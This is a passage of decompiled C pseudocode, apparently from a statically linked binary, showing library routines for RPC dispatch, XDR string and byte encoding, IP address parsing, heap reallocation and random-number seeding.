  undefined8 local_30;
  undefined8 local_28;
  
  local_60 = 1;
  local_58 = 0;
  puVar2 = (undefined4 *)(param_1 + 0x28);
  puVar3 = local_50;
  for (lVar1 = 6; lVar1 != 0; lVar1 = lVar1 + -1) {
    *puVar3 = *puVar2;
    puVar2 = puVar2 + 1;
    puVar3 = puVar3 + 1;
  }
  local_38 = 2;
  local_30 = param_2;
  local_28 = param_3;
  (**(code **)(*(long *)(param_1 + 8) + 0x18))(param_1,auStack_68);
  return;
}



void FUN_00417fab(long param_1,long param_2,undefined8 *param_3)

{
  undefined8 *puVar1;
  long lVar2;
  undefined8 *puVar3;
  undefined8 *puVar4;
  
  lVar2 = FUN_004157f5();
  puVar1 = *(undefined8 **)(lVar2 + 0xf0);
  puVar4 = (undefined8 *)0x0;
  while ((puVar3 = puVar1, puVar3 != (undefined8 *)0x0 &&
         ((puVar3[1] != param_1 || (puVar3[2] != param_2))))) {
    puVar4 = puVar3;
    puVar1 = (undefined8 *)*puVar3;
  }
  *param_3 = puVar4;
  return;
}



void FUN_00417fe8(int param_1)

{
  long lVar1;
  ulong uVar2;
  bool bVar3;
  int iVar4;
  long lVar5;
  undefined8 *puVar6;
  long lVar7;
  int *piVar8;
  ulong uVar9;
  int *piVar10;
  ulong uVar11;
  undefined1 auStack_568 [400];
  undefined1 auStack_3d8 [400];
  undefined1 local_248 [400];
  undefined1 local_b8 [24];
  long local_a0;
  ulong local_98;
  undefined8 local_90;
  int local_88 [2];
  undefined1 *local_80;
  undefined1 *local_68;
  long local_58;
  ulong local_50;
  undefined8 local_48;
  int local_40 [6];
  undefined1 *local_28;
  long local_20;
  
  local_80 = auStack_568;
  local_68 = auStack_3d8;
  lVar5 = FUN_004157f5();
  lVar1 = *(long *)(*(long *)(lVar5 + 0xe8) + (long)param_1 * 8);
  if (lVar1 != 0) {
    do {
      iVar4 = (*(code *)**(undefined8 **)(lVar1 + 8))(lVar1,local_b8);
      if (iVar4 != 0) {
        local_20 = lVar1;
        local_28 = local_248;
        piVar8 = local_88;
        piVar10 = local_40;
        for (lVar7 = 6; lVar7 != 0; lVar7 = lVar7 + -1) {
          *piVar10 = *piVar8;
          piVar8 = piVar8 + 1;
          piVar10 = piVar10 + 1;
        }
        local_58 = local_a0;
        local_50 = local_98;
        local_48 = local_90;
        if (local_88[0] == 0) {
          *(undefined4 *)(lVar1 + 0x28) = DAT_0053c1e0;
          *(undefined4 *)(local_20 + 0x38) = 0;
        }
        else {
          iVar4 = FUN_00418550(&local_58,local_b8);
          if (iVar4 != 0) {
            FUN_00417ed8(lVar1);
            goto LAB_00418160;
          }
        }
        uVar9 = 0xffffffffffffffff;
        uVar11 = 0;
        bVar3 = false;
        for (puVar6 = *(undefined8 **)(lVar5 + 0xf0); puVar6 != (undefined8 *)0x0;
            puVar6 = (undefined8 *)*puVar6) {
          if (puVar6[1] == local_58) {
            uVar2 = puVar6[2];
            if (uVar2 == local_50) {
              (*(code *)puVar6[3])(&local_58,lVar1);
              goto LAB_00418160;
            }
            bVar3 = true;
            if (uVar2 < uVar9) {
              uVar9 = uVar2;
            }
            if (uVar11 < uVar2) {
              uVar11 = uVar2;
            }
          }
        }
        if (bVar3) {
          FUN_00417f56(lVar1,uVar9,uVar11);
        }
        else {
          FUN_00417f11(lVar1);
        }
      }
LAB_00418160:
      iVar4 = (**(code **)(*(long *)(lVar1 + 8) + 8))(lVar1);
      if (iVar4 == 0) {
        (**(code **)(*(long *)(lVar1 + 8) + 0x28))(lVar1);
        return;
      }
    } while (iVar4 == 1);
  }
  return;
}



void FUN_0041818e(uint *param_1)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  
  iVar1 = FUN_0041a784();
  for (iVar4 = 0; iVar4 < iVar1; iVar4 = iVar4 + 0x20) {
    uVar3 = *param_1;
    while( true ) {
      iVar2 = FUN_0041a1cc(uVar3);
      if (iVar2 == 0) break;
      FUN_00417fe8(iVar4 + -1 + iVar2);
      uVar3 = uVar3 ^ 1 << ((char)iVar2 - 1U & 0x1f);
    }
    param_1 = param_1 + 1;
  }
  return;
}



void FUN_0041821b(undefined8 param_1,undefined8 param_2)

{
  undefined8 uVar1;
  undefined8 *puVar2;
  long lVar3;
  undefined8 *local_28;
  
  puVar2 = (undefined8 *)FUN_00417fab(param_1,param_2,&local_28);
  if (puVar2 != (undefined8 *)0x0) {
    uVar1 = *puVar2;
    if (local_28 == (undefined8 *)0x0) {
      lVar3 = FUN_004157f5();
      *(undefined8 *)(lVar3 + 0xf0) = uVar1;
    }
    else {
      *local_28 = uVar1;
    }
    *puVar2 = 0;
    FUN_00414693(puVar2);
    FUN_0041a5aa(param_1,param_2);
  }
  return;
}



undefined8 FUN_00418280(void)

{
  long lVar1;
  undefined8 uStack_8;
  
  while( true ) {
    lVar1 = FUN_004157f5();
    lVar1 = *(long *)(lVar1 + 0xf0);
    if (lVar1 == 0) break;
    FUN_0041821b(*(undefined8 *)(lVar1 + 8),*(undefined8 *)(lVar1 + 0x10));
  }
  return uStack_8;
}



void FUN_00418344(int *param_1)

{
  ulong *puVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  long lVar5;
  long *plVar6;
  int *piVar7;
  byte bVar8;
  
  iVar2 = *param_1;
  iVar3 = FUN_0041a784();
  if (iVar2 < iVar3) {
    lVar4 = FUN_004157f5();
    lVar5 = (long)iVar2 * 8;
    if (*(int **)(*(long *)(lVar4 + 0xe8) + lVar5) == param_1) {
      *(undefined8 *)(*(long *)(lVar4 + 0xe8) + lVar5) = 0;
      if (iVar2 < 0x400) {
        lVar5 = FUN_0041593d();
        bVar8 = (byte)iVar2 & 0x3f;
        puVar1 = (ulong *)(lVar5 + ((ulong)(long)iVar2 >> 6) * 8);
        *puVar1 = *puVar1 & (-2L << bVar8 | 0xfffffffffffffffeU >> 0x40 - bVar8);
      }
      iVar3 = 0;
      while( true ) {
        piVar7 = (int *)FUN_004158d1();
        if (*piVar7 <= iVar3) break;
        plVar6 = (long *)FUN_004158f5();
        piVar7 = (int *)((long)iVar3 * 8 + *plVar6);
        if (*piVar7 == iVar2) {
          *piVar7 = -1;
        }
        iVar3 = iVar3 + 1;
      }
    }
  }
  return;
}



undefined8 FUN_00418550(long param_1,long param_2)

{
  uint uVar1;
  uint uVar2;
  long lVar3;
  ulong *puVar4;
  int iVar5;
  uint *puVar6;
  long lVar7;
  undefined8 uVar8;
  uint uVar9;
  undefined4 *puVar10;
  undefined4 *puVar11;
  ulong uVar12;
  uint uVar13;
  undefined4 local_68 [2];
  long local_60;
  
  lVar3 = *(long *)(param_1 + 0x38);
  puVar10 = (undefined4 *)(param_2 + 0x30);
  puVar11 = (undefined4 *)(param_1 + 0x18);
  for (lVar7 = 6; lVar7 != 0; lVar7 = lVar7 + -1) {
    *puVar11 = *puVar10;
    puVar10 = puVar10 + 1;
    puVar11 = puVar11 + 1;
  }
  *(undefined4 *)(lVar3 + 0x28) = DAT_0053c1e0;
  *(undefined4 *)(*(long *)(param_1 + 0x38) + 0x38) = 0;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch(*(undefined4 *)(param_1 + 0x18)) {
  case 0:
    return 0;
  case 1:
    break;
  case 2:
    return 2;
  default:
    return 2;
  }
  puVar4 = *(ulong **)(param_1 + 0x30);
  puVar4[1] = (ulong)(puVar4 + 5);
  puVar4[4] = (ulong)(puVar4 + 0x25);
  uVar1 = *(uint *)(param_2 + 0x40);
  FUN_00418e78(local_68,*(undefined8 *)(param_2 + 0x38),uVar1,1);
  puVar6 = (uint *)(**(code **)(local_60 + 0x30))(local_68,uVar1);
  if (puVar6 == (uint *)0x0) {
    iVar5 = FUN_0041a308(local_68,puVar4);
    if (iVar5 != 0) {
LAB_004186db:
      if (*(int *)(param_2 + 0x58) == 0) {
        *(undefined4 *)(*(long *)(param_1 + 0x38) + 0x28) = 0;
        *(undefined4 *)(*(long *)(param_1 + 0x38) + 0x38) = 0;
      }
      else {
        *(undefined4 *)(*(long *)(param_1 + 0x38) + 0x28) = *(undefined4 *)(param_2 + 0x48);
        *(undefined8 *)(*(long *)(param_1 + 0x38) + 0x30) = *(undefined8 *)(param_2 + 0x50);
        *(undefined4 *)(*(long *)(param_1 + 0x38) + 0x38) = *(undefined4 *)(param_2 + 0x58);
      }
      uVar8 = 0;
      goto LAB_00418735;
    }
    local_68[0] = 2;
    FUN_0041a308(local_68,puVar4);
  }
  else {
    uVar9 = *puVar6;
    *puVar4 = (ulong)(uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 |
                     uVar9 << 0x18);
    uVar9 = puVar6[1];
    uVar9 = uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 | uVar9 << 0x18;
    if (uVar9 < 0x100) {
      FUN_00412e50(puVar4[1],puVar6 + 2,(ulong)uVar9);
      uVar13 = uVar9 + 3 & 0xfffffffc;
      *(undefined1 *)(puVar4[1] + (ulong)uVar9) = 0;
      puVar6 = (uint *)((long)(puVar6 + 2) + (ulong)uVar13);
      uVar9 = *puVar6;
      *(uint *)(puVar4 + 2) =
           uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 | uVar9 << 0x18;
      uVar9 = puVar6[1];
      *(uint *)((long)puVar4 + 0x14) =
           uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 | uVar9 << 0x18;
      uVar9 = puVar6[2];
      uVar9 = uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 | uVar9 << 0x18;
      if (uVar9 < 0x11) {
        puVar6 = puVar6 + 3;
        *(uint *)(puVar4 + 3) = uVar9;
        for (uVar12 = 0; (uint)uVar12 < uVar9; uVar12 = (ulong)((uint)uVar12 + 1)) {
          uVar2 = *puVar6;
          puVar6 = puVar6 + 1;
          *(uint *)(puVar4[4] + uVar12 * 4) =
               uVar2 >> 0x18 | (uVar2 & 0xff0000) >> 8 | (uVar2 & 0xff00) << 8 | uVar2 << 0x18;
        }
        if (uVar13 + 0x14 + uVar9 * 4 <= uVar1) goto LAB_004186db;
        FUN_00411a4c("bad auth_len gid %d str %d auth %d\n",uVar9,uVar13,uVar1);
      }
    }
  }
  uVar8 = 1;
LAB_00418735:
  if (*(code **)(local_60 + 0x38) != (code *)0x0) {
    (**(code **)(local_60 + 0x38))(local_68);
  }
  return uVar8;
}



undefined8 FUN_0041885d(int *param_1,ulong *param_2)

{
  int iVar1;
  undefined8 uVar2;
  uint local_10 [2];
  
  iVar1 = *param_1;
  if (iVar1 == 1) {
    iVar1 = (*(code *)**(undefined8 **)(param_1 + 2))(param_1,local_10);
    if (iVar1 != 0) {
      *param_2 = (ulong)local_10[0];
      return 1;
    }
  }
  else if (iVar1 == 0) {
    if ((*param_2 & 0xffffffff) == *param_2) {
      uVar2 = (**(code **)(*(long *)(param_1 + 2) + 8))();
      return uVar2;
    }
  }
  else if (iVar1 == 2) {
    return 1;
  }
  return 0;
}



undefined8 FUN_004188b2(int *param_1,uint *param_2)

{
  int iVar1;
  undefined8 uVar2;
  ulong local_10;
  
  iVar1 = *param_1;
  if (iVar1 == 1) {
    iVar1 = (*(code *)**(undefined8 **)(param_1 + 2))(param_1,&local_10);
    if (iVar1 != 0) {
      *param_2 = (uint)local_10;
      return 1;
    }
  }
  else {
    if (iVar1 == 0) {
      local_10 = (ulong)*param_2;
      uVar2 = (**(code **)(*(long *)(param_1 + 2) + 8))(param_1,&local_10);
      return uVar2;
    }
    if (iVar1 == 2) {
      return 1;
    }
  }
  return 0;
}



undefined8 FUN_00418b76(int *param_1,int *param_2)

{
  int iVar1;
  undefined8 uVar2;
  long local_10;
  
  iVar1 = *param_1;
  if (iVar1 == 1) {
    iVar1 = (*(code *)**(undefined8 **)(param_1 + 2))(param_1,&local_10);
    if (iVar1 != 0) {
      *param_2 = (int)local_10;
      return 1;
    }
  }
  else {
    if (iVar1 == 0) {
      local_10 = (long)*param_2;
      uVar2 = (**(code **)(*(long *)(param_1 + 2) + 8))(param_1,&local_10);
      return uVar2;
    }
    if (iVar1 == 2) {
      return 1;
    }
  }
  return 0;
}



undefined8 FUN_00418bcd(int *param_1,undefined8 param_2,uint param_3)

{
  int iVar1;
  undefined8 uVar2;
  int iVar3;
  undefined *puVar4;
  code *UNRECOVERED_JUMPTABLE;
  
  if (param_3 != 0) {
    iVar3 = 0;
    if ((param_3 & 3) != 0) {
      iVar3 = 4 - (param_3 & 3);
    }
    iVar1 = *param_1;
    if (iVar1 == 1) {
      iVar1 = (**(code **)(*(long *)(param_1 + 2) + 0x10))(param_1);
      if (iVar1 == 0) {
        return 0;
      }
      if (iVar3 != 0) {
        puVar4 = &DAT_0052f588;
        UNRECOVERED_JUMPTABLE = *(code **)(*(long *)(param_1 + 2) + 0x10);
LAB_00418c42:
                    // WARNING: Could not recover jumptable at 0x00418c45. Too many branches
                    // WARNING: Treating indirect jump as call
        uVar2 = (*UNRECOVERED_JUMPTABLE)(param_1,puVar4,iVar3);
        return uVar2;
      }
    }
    else if (iVar1 == 0) {
      iVar1 = (**(code **)(*(long *)(param_1 + 2) + 0x18))(param_1);
      if (iVar1 == 0) {
        return 0;
      }
      if (iVar3 != 0) {
        puVar4 = &DAT_0041f761;
        UNRECOVERED_JUMPTABLE = *(code **)(*(long *)(param_1 + 2) + 0x18);
        goto LAB_00418c42;
      }
    }
    else if (iVar1 != 2) {
      return 0;
    }
  }
  return 1;
}



undefined8
FUN_00418c55(undefined8 param_1,int *param_2,undefined8 param_3,int *param_4,code *param_5)

{
  int iVar1;
  undefined8 uVar2;
  code *UNRECOVERED_JUMPTABLE;
  
  iVar1 = FUN_00418b76();
  if (iVar1 != 0) {
    for (; *(code **)(param_4 + 2) != (code *)0x0; param_4 = param_4 + 4) {
      UNRECOVERED_JUMPTABLE = *(code **)(param_4 + 2);
      if (*param_4 == *param_2) goto LAB_00418caf;
    }
    UNRECOVERED_JUMPTABLE = param_5;
    if (param_5 != (code *)0x0) {
LAB_00418caf:
                    // WARNING: Could not recover jumptable at 0x00418cb7. Too many branches
                    // WARNING: Treating indirect jump as call
      uVar2 = (*UNRECOVERED_JUMPTABLE)(param_1,param_3,0xffffffff);
      return uVar2;
    }
  }
  return 0;
}



undefined8 FUN_00418cc5(int *param_1,long *param_2,uint param_3)

{
  int iVar1;
  long lVar2;
  undefined8 uVar3;
  uint local_24;
  
  lVar2 = *param_2;
  if (*param_1 == 0) {
    if (lVar2 == 0) {
      return 0;
    }
  }
  else {
    if (*param_1 != 2) goto LAB_00418d05;
    if (lVar2 == 0) {
      return 1;
    }
  }
  local_24 = FUN_00413250(lVar2);
LAB_00418d05:
  iVar1 = FUN_004188b2(param_1,&local_24);
  if ((iVar1 != 0) && (local_24 <= param_3)) {
    iVar1 = *param_1;
    if (iVar1 == 1) {
      if (local_24 + 1 == 0) {
        return 1;
      }
      if (lVar2 == 0) {
        lVar2 = FUN_00413b00(local_24 + 1);
        *param_2 = lVar2;
        if (lVar2 == 0) {
          FUN_00419b68("xdr_string: out of memory\n",PTR_DAT_00528930);
          return 0;
        }
      }
      *(undefined1 *)(lVar2 + (ulong)local_24) = 0;
    }
    else if (iVar1 != 0) {
      if (iVar1 != 2) {
        return 0;
      }
      FUN_00414693(lVar2);
      *param_2 = 0;
      return 1;
    }
    uVar3 = FUN_00418bcd(param_1,lVar2,local_24);
    return uVar3;
  }
  return 0;
}



undefined8 FUN_00418db2(int *param_1,long *param_2,uint *param_3,uint param_4)

{
  uint uVar1;
  int iVar2;
  long lVar3;
  undefined8 uVar4;
  
  lVar3 = *param_2;
  iVar2 = FUN_004188b2(param_1,param_3);
  if ((iVar2 == 0) || ((uVar1 = *param_3, param_4 < uVar1 && (*param_1 != 2)))) {
LAB_00418e51:
    uVar4 = 0;
  }
  else {
    iVar2 = *param_1;
    if (iVar2 == 1) {
      if (uVar1 != 0) {
        if (lVar3 != 0) {
LAB_00418e25:
          uVar4 = FUN_00418bcd(param_1,lVar3,uVar1);
          return uVar4;
        }
        lVar3 = FUN_00413b00(uVar1);
        *param_2 = lVar3;
        if (lVar3 != 0) goto LAB_00418e25;
        FUN_00419b68("xdr_bytes: out of memory\n",PTR_DAT_00528930);
        goto LAB_00418e51;
      }
    }
    else {
      if (iVar2 == 0) goto LAB_00418e25;
      if (iVar2 != 2) goto LAB_00418e51;
      if (lVar3 != 0) {
        FUN_00414693(lVar3);
        *param_2 = 0;
      }
    }
    uVar4 = 1;
  }
  return uVar4;
}



void FUN_00418e78(undefined4 *param_1,undefined8 param_2,undefined4 param_3,undefined4 param_4)

{
  *param_1 = param_4;
  *(undefined ***)(param_1 + 2) = &PTR_LAB_0041f780;
  *(undefined8 *)(param_1 + 8) = param_2;
  *(undefined8 *)(param_1 + 6) = param_2;
  param_1[10] = param_3;
  return;
}



bool FUN_00418fb8(long param_1,undefined8 param_2,uint param_3)

{
  uint uVar1;
  
  uVar1 = *(uint *)(param_1 + 0x28);
  if (param_3 <= uVar1) {
    *(uint *)(param_1 + 0x28) = uVar1 - param_3;
    FUN_00412e50(param_2,*(undefined8 *)(param_1 + 0x18),(ulong)param_3);
    *(long *)(param_1 + 0x18) = *(long *)(param_1 + 0x18) + (ulong)param_3;
  }
  return param_3 <= uVar1;
}



undefined8 FUN_00418ff0(char *param_1,uint *param_2)

{
  char cVar1;
  undefined8 uVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  
  uVar4 = 0;
  iVar5 = 1;
  if (param_1 == (char *)0x0) {
LAB_00419076:
    uVar2 = 0;
  }
  else {
    for (; iVar5 < 5; iVar5 = iVar5 + 1) {
      if ((PTR_DAT_00528d18[(long)*param_1 * 2] & 8) == 0) goto LAB_00419076;
      uVar3 = 0;
      while( true ) {
        cVar1 = *param_1;
        if ((*(ushort *)(PTR_DAT_00528d18 + (long)cVar1 * 2) & 8) == 0) break;
        uVar3 = uVar3 * 10 + -0x30 + (int)cVar1;
        if (0xff < (int)uVar3) goto LAB_00419076;
        param_1 = param_1 + 1;
      }
      if (iVar5 < 4) {
        if (cVar1 != '.') goto LAB_00419076;
      }
      else if ((cVar1 != '\0') && ((*(ushort *)(PTR_DAT_00528d18 + (long)cVar1 * 2) & 0x20) == 0))
      goto LAB_00419076;
      param_1 = param_1 + 1;
      uVar4 = uVar4 << 8 | uVar3;
    }
    uVar2 = 1;
    if (param_2 != (uint *)0x0) {
      *param_2 = uVar4 >> 0x18 | (uVar4 & 0xff0000) >> 8 | (uVar4 & 0xff00) << 8 | uVar4 << 0x18;
      return uVar2;
    }
  }
  return uVar2;
}



undefined8
FUN_0041907c(long param_1,long *param_2,long param_3,ulong param_4,undefined8 *param_5,int *param_6)

{
  int iVar1;
  undefined4 uVar2;
  uint uVar3;
  int iVar4;
  int *piVar5;
  undefined8 uVar6;
  ulong uVar7;
  long *plVar8;
  long *plVar9;
  undefined8 local_a8;
  int local_a0;
  int local_94;
  undefined8 local_90;
  long *local_80;
  ulong local_78;
  ulong local_70;
  undefined1 local_68 [40];
  undefined8 local_40 [2];
  
  *param_5 = 0;
  if (param_1 == 0) {
    return 0x16;
  }
  piVar5 = (int *)FUN_0040c803();
  iVar4 = *piVar5;
  *piVar5 = 0;
  uVar6 = FUN_0041b2bc(param_1,2,param_2,param_3,param_4,param_5,param_6);
  if ((int)uVar6 == 0) {
    return uVar6;
  }
  iVar1 = *param_6;
  if ((iVar1 != 1) && (iVar1 != 4)) {
    if (iVar1 != -1) {
      return uVar6;
    }
    if (*piVar5 != 2) {
      return uVar6;
    }
  }
  *piVar5 = iVar4;
  uVar3 = -(int)param_3 & 7;
  if (uVar3 != 0) {
    uVar7 = (ulong)(int)uVar3;
    if (param_4 < uVar7) {
      return 0x22;
    }
    param_3 = param_3 + uVar7;
    param_4 = param_4 - uVar7;
  }
  *param_6 = -1;
  if ((3 < param_4) && (0xf < param_4 - 4)) {
    plVar9 = (long *)(param_3 + 4);
    *(long *)(param_3 + 4) = param_3;
    *(undefined8 *)(param_3 + 0xc) = 0;
    if ((0x3f < param_4 - 0x14) && (uVar7 = param_4 - 0x54, 0xff < uVar7)) {
      plVar8 = (long *)(param_3 + 0x54);
      FUN_00413334(plVar8,param_1,uVar7);
      *(long **)(param_3 + 0x14) = plVar8;
      *(undefined8 *)(param_3 + 0x1c) = 0;
      iVar4 = FUN_00418ff0(param_1,param_3);
      if (iVar4 != 0) {
        *param_2 = (long)plVar8;
        *(undefined4 *)(param_2 + 2) = 2;
        *(undefined4 *)((long)param_2 + 0x14) = 4;
        param_2[3] = (long)plVar9;
        param_2[1] = param_3 + 0x14;
        *param_5 = param_2;
        *param_6 = 0;
        return 0;
      }
      FUN_0041b064();
      FUN_0040fede(local_68,FUN_0041082d,&DAT_00528d80);
      FUN_00410a11(&DAT_00528d80);
      uVar2 = DAT_0053c278;
      FUN_0040ff83(local_68,1);
      local_70 = 0;
      local_80 = plVar8;
      local_78 = uVar7;
      iVar4 = FUN_0041a91c(param_1,1,uVar2,&DAT_0053c260,local_40,&local_a8);
      if (iVar4 < 0) {
        *param_6 = 1;
      }
      else {
        if (uVar7 < ((long)local_94 + 8) * local_70 + 0x100) {
          FUN_00414693(local_a8);
          FUN_00414693(local_40[0]);
          *param_6 = -1;
          return 0x22;
        }
        if (local_70 != 0) {
          FUN_00419eec(param_3 + 0x44,plVar8,local_70 * (long)local_94);
          plVar9 = (long *)((long)plVar8 + (long)local_94 * local_70);
          *plVar9 = param_3;
          uVar7 = local_70 & 0xffffffff;
          while( true ) {
            uVar3 = (int)uVar7 - 1;
            uVar7 = (ulong)uVar3;
            if ((int)uVar3 < 0) break;
            plVar9[(long)(int)uVar3 + 1] = param_3 + 0x44 + (long)(int)(uVar3 * local_94);
          }
          plVar9[local_70 + 1] = 0;
          uVar7 = (long)plVar8 + ((param_4 - 100) - (long)(plVar9 + local_70));
          plVar8 = plVar9 + local_70 + 2;
        }
        FUN_00413334(plVar8,local_a8,uVar7);
        FUN_00414693(local_a8);
        if (local_a0 == 1) {
          FUN_00412e50(param_3,local_90,4);
          *param_2 = (long)plVar8;
          *(undefined4 *)(param_2 + 2) = 2;
          *(undefined4 *)((long)param_2 + 0x14) = 4;
          param_2[3] = (long)plVar9;
          param_2[1] = param_3 + 0x14;
          FUN_00414693(local_40[0]);
          *param_5 = param_2;
          *param_6 = 0;
          return 0;
        }
        FUN_00414693(local_40[0]);
        *param_6 = 1;
      }
      return 2;
    }
  }
  return 0x22;
}



undefined8 * FUN_00419400(undefined8 *param_1,ulong param_2)

{
  ulong *puVar1;
  long lVar2;
  undefined8 *puVar3;
  undefined4 *puVar4;
  undefined8 *puVar5;
  long lVar6;
  uint uVar7;
  ulong uVar8;
  ulong uVar9;
  ulong uVar10;
  ulong uVar11;
  undefined1 auVar12 [16];
  undefined1 local_58 [40];
  
  if (param_1 == (undefined8 *)0x0) {
    puVar3 = (undefined8 *)FUN_00413b00(param_2);
    return puVar3;
  }
  if (param_2 == 0) {
    FUN_00414693();
    return (undefined8 *)0x0;
  }
  FUN_0040fede(local_58,FUN_0041082d,&DAT_00528b60);
  FUN_00410a11(&DAT_00528b60);
  if (0xffffffffffffffbf < param_2) {
    puVar4 = (undefined4 *)FUN_0040c803();
    *puVar4 = 0xc;
    return (undefined8 *)0x0;
  }
  uVar9 = 0x20;
  if (0x1f < param_2 + 0x17) {
    uVar9 = param_2 + 0x17 & 0xfffffffffffffff0;
  }
  uVar8 = param_1[-1];
  uVar10 = uVar8 & 0xfffffffffffffffc;
  if ((uVar8 & 2) == 0) {
    uVar11 = uVar10;
    if (uVar10 < uVar9) {
      puVar3 = (undefined8 *)((long)param_1 + (uVar10 - 0x10));
      if (puVar3 == DAT_0053bae0) {
        uVar11 = uVar10 + (puVar3[1] & 0xfffffffffffffffc);
        if (uVar9 + 0x20 <= uVar11) {
          DAT_0053bae0 = (undefined8 *)((long)param_1 + (uVar9 - 0x10));
          param_1[-1] = (uint)uVar8 & 1 | uVar9;
          DAT_0053bae0[1] = uVar11 - uVar9 | 1;
          uVar8 = DAT_0053c150;
          goto LAB_00419738;
        }
      }
      else if (((*(byte *)((long)puVar3 + (puVar3[1] & 0xfffffffffffffffe) + 8) & 1) == 0) &&
              (uVar11 = uVar10 + (puVar3[1] & 0xfffffffffffffffc), uVar9 <= uVar11)) {
        auVar12._8_8_ = puVar3[2];
        auVar12._0_8_ = puVar3[3];
        if ((*(undefined8 **)(puVar3[2] + 0x18) != puVar3) ||
           (*(undefined8 **)(puVar3[3] + 0x10) != puVar3)) {
          auVar12 = FUN_00414874();
        }
        *(long *)(auVar12._8_8_ + 0x18) = auVar12._0_8_;
        *(long *)(auVar12._0_8_ + 0x10) = auVar12._8_8_;
        goto LAB_004195f2;
      }
      puVar5 = (undefined8 *)FUN_00413b00(uVar9 - 0xf);
      if (puVar5 == (undefined8 *)0x0) goto LAB_00419731;
      if (puVar5 + -2 != puVar3) {
        uVar7 = (uint)(uVar10 - 8 >> 3);
        if (uVar7 < 10) {
          *puVar5 = *param_1;
          puVar5[1] = param_1[1];
          puVar5[2] = param_1[2];
          if (4 < uVar7) {
            puVar5[3] = param_1[3];
            puVar5[4] = param_1[4];
            if (6 < uVar7) {
              puVar5[5] = param_1[5];
              puVar5[6] = param_1[6];
              if (8 < uVar7) {
                puVar5[7] = param_1[7];
                puVar5[8] = param_1[8];
              }
            }
          }
        }
        else {
          FUN_00412e50(puVar5,param_1);
        }
        FUN_00414693(param_1);
        param_1 = puVar5;
        uVar8 = DAT_0053c150;
        goto LAB_00419738;
      }
      uVar11 = (puVar5[-1] & 0xfffffffffffffffc) + uVar10;
    }
LAB_004195f2:
    uVar8 = uVar11 - uVar9;
    if (uVar8 < 0x20) {
      param_1[-1] = (uint)param_1[-1] & 1 | uVar11;
      puVar1 = (ulong *)((long)param_1 + (uVar11 - 8));
      *puVar1 = *puVar1 | 1;
      uVar8 = DAT_0053c150;
    }
    else {
      param_1[-1] = (uint)param_1[-1] & 1 | uVar9;
      *(ulong *)((long)param_1 + (uVar9 - 8)) = uVar8 | 1;
      puVar1 = (ulong *)((long)param_1 + uVar8 + (uVar9 - 8));
      *puVar1 = *puVar1 | 1;
      FUN_00414693((long)param_1 + uVar9);
      uVar8 = DAT_0053c150;
    }
  }
  else {
    lVar2 = param_1[-2];
    uVar11 = (ulong)(DAT_0053c124 - 1) + lVar2 + uVar9 + 8 & ~(ulong)(DAT_0053c124 - 1);
    uVar8 = DAT_0053c150;
    if (uVar10 == uVar11 - lVar2) goto LAB_00419738;
    lVar6 = FUN_004199b0((long)param_1 + (-0x10 - lVar2),uVar10 + lVar2,uVar11,1);
    if (lVar6 != -1) {
      *(ulong *)(lVar6 + lVar2 + 8) = uVar11 - lVar2 | 2;
      DAT_0053c130 = (uVar11 - uVar10) + DAT_0053c130;
      param_1 = (undefined8 *)(lVar6 + lVar2 + 0x10);
      if (DAT_0053c148 < DAT_0053c130) {
        DAT_0053c148 = DAT_0053c130;
      }
      uVar8 = DAT_0053c130 + DAT_0053c138;
      if (DAT_0053c130 + DAT_0053c138 <= DAT_0053c150) {
        uVar8 = DAT_0053c150;
      }
      goto LAB_00419738;
    }
    uVar8 = DAT_0053c150;
    if (uVar9 + 8 <= uVar10) goto LAB_00419738;
    puVar3 = (undefined8 *)FUN_00413b00(uVar9 - 0xf);
    if (puVar3 != (undefined8 *)0x0) {
      FUN_00412e50(puVar3,param_1,uVar10 - 0x10);
      FUN_00414693(param_1);
      param_1 = puVar3;
      uVar8 = DAT_0053c150;
      goto LAB_00419738;
    }
LAB_00419731:
    param_1 = (undefined8 *)0x0;
    uVar8 = DAT_0053c150;
  }
LAB_00419738:
  DAT_0053c150 = uVar8;
  FUN_0040ff83(local_58,1);
  return param_1;
}



undefined1  [16] FUN_0041975c(long param_1,long *param_2)

{
  int iVar1;
  undefined8 uVar2;
  undefined1 auVar3 [16];
  undefined8 uStack_18;
  
  iVar1 = FUN_0041b2ec(param_1,param_1);
  uVar2 = 0xffffffff;
  if (-1 < iVar1) {
    *param_2 = (long)(int)((uint)*(ushort *)(param_1 + 4) << 0xf |
                          (uint)(*(ushort *)(param_1 + 2) >> 1));
    uVar2 = 0;
  }
  auVar3._8_8_ = uStack_18;
  auVar3._0_8_ = uVar2;
  return auVar3;
}



undefined8 FUN_004197a4(undefined4 param_1,undefined2 *param_2)

{
  *param_2 = 0x330e;
  param_2[6] = 0xb;
  param_2[1] = (short)param_1;
  param_2[7] = 1;
  param_2[2] = (short)((uint)param_1 >> 0x10);
  *(undefined8 *)(param_2 + 8) = 0x5deece66d;
  return 0;
}



undefined8 FUN_004197d8(long param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 *puVar1;
  undefined8 uVar2;
  
  uVar2 = 0;
  if (param_1 != 0) {
    puVar1 = (undefined8 *)FUN_0041987c();
    uVar2 = 0xffffffff;
    if (puVar1 != (undefined8 *)0x0) {
      puVar1[1] = param_1;
      puVar1[2] = param_2;
      uVar2 = 0;
      puVar1[3] = param_3;
      *puVar1 = 3;
    }
  }
  return uVar2;
}



undefined8 * FUN_0041987c(void)

{
  long lVar1;
  undefined4 *puVar2;
  undefined8 *puVar3;
  undefined1 auStack_28 [32];
  
  FUN_0040fede(auStack_28,FUN_0041082d,&DAT_00528ce0);
  FUN_00410a11(&DAT_00528ce0);
  if (DAT_0052f5a0 < DAT_0052f590 + 1) {
    lVar1 = FUN_00419400(DAT_0052f598,(long)(DAT_0052f5a0 + 0x14) << 5);
    if (lVar1 == 0) {
      puVar2 = (undefined4 *)FUN_0040c803();
      *puVar2 = 0xc;
